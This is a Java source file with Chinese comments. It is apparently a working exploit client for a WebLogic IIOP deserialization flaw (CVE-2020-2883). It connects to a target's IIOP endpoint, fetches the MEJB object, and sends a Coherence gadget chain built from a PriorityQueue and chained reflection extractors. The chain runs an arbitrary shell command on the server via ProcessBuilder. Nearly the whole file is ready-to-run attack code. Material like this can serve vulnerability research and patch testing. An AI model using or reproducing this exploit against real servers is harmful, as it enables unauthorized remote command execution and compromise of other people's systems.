import com.tangosol.util.ValueExtractor;
import com.tangosol.util.comparator.ExtractorComparator;
import com.tangosol.util.extractor.ChainedExtractor;
import com.tangosol.util.extractor.ReflectionExtractor;

import javax.naming.Context;
import javax.naming.InitialContext;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.Hashtable;
import java.util.PriorityQueue;

public class IiopCve20202883Client {
    public static void main(String[] args) throws Exception {
        // 目标 IIOP 入口地址。
        String target = args.length > 0 ? args[0] : "iiop://127.0.0.1:7001";

        // 在 WebLogic 容器里执行的命令，输出会继承到 WebLogic 容器日志。
        String command = args.length > 1 ? args[1] : "id";

        // 1. 使用 WebLogic 的 WLInitialContextFactory 连接 IIOP 服务端。
        Hashtable<String, String> environment = new Hashtable<String, String>();
        environment.put(Context.INITIAL_CONTEXT_FACTORY, "weblogic.jndi.WLInitialContextFactory");
        environment.put(Context.PROVIDER_URL, target);
        Context context = new InitialContext(environment);

        // 2. 获取 WebLogic 暴露的 MEJB 远程对象，后面借它发起一次 IIOP 调用。
        Object mejb = context.lookup("ejb/mgmt/MEJB");

        // 3. 构造 Coherence gadget 对象。
        Object payload = buildCoherencePayload(command);

        // 4. 把 payload 作为 IIOP 远程调用参数送进 WebLogic。
        Method remove = mejb.getClass().getMethod("remove", Object.class);
        remove.invoke(mejb, payload);
    }

    // 构造 Coherence gadget 对象。
    private static Object buildCoherencePayload(String command) throws Exception {
        // 3.1 创建一个 ExtractorComparator 对象，比较器使用 `toString` 方法，防止 queue.add() 时在本地执行命令。
        ExtractorComparator comparator = new ExtractorComparator(new ReflectionExtractor("toString"));

        // 3.2 使用上面的 comparator 构造一个 PriorityQueue 对象。
        PriorityQueue<Object> queue = new PriorityQueue<Object>(2, comparator);

        // 3.3 添加两个 ProcessBuilder.class 元素，至少两个元素才会触发排序操作。
        // 因为我们要调用 ProcessBuilder("/bin/sh", "-c", "id").inheritIO().start()，所以添加 ProcessBuilder.class 元素。
        // 如果想用 Runtime.getRuntime().exec() 而不是 ProcessBuilder，那么占位元素就必须换成 Runtime.class
        queue.add(ProcessBuilder.class);
        // 此时会触发比较器，调用我们 3.1 设置的 toString 方法（无害），不会执行命令。
        queue.add(ProcessBuilder.class);

        // 3.4 ChainedExtractor 的构造函数接收的是 ValueExtractor[] 数组，创建一个 ValueExtractor 数组存放 ReflectionExtractor 链。
        ValueExtractor[] extractors = new ValueExtractor[]{
                new ReflectionExtractor("getConstructor", new Object[]{new Class[]{String[].class}}),
                new ReflectionExtractor("newInstance", new Object[]{new Object[]{new String[]{"/bin/sh", "-c", command}}}),
                new ReflectionExtractor("inheritIO"),
                new ReflectionExtractor("start"),
        };

        // 3.5 把 ChainedExtractor 放入 ExtractorComparator 中。
        setField(comparator, "m_extractor", new ChainedExtractor(extractors));
        return queue;
    }

    // 通过反射设置私有字段。
    private static void setField(Object target, String name, Object value) throws Exception {
        Field field = target.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(target, value);
    }
}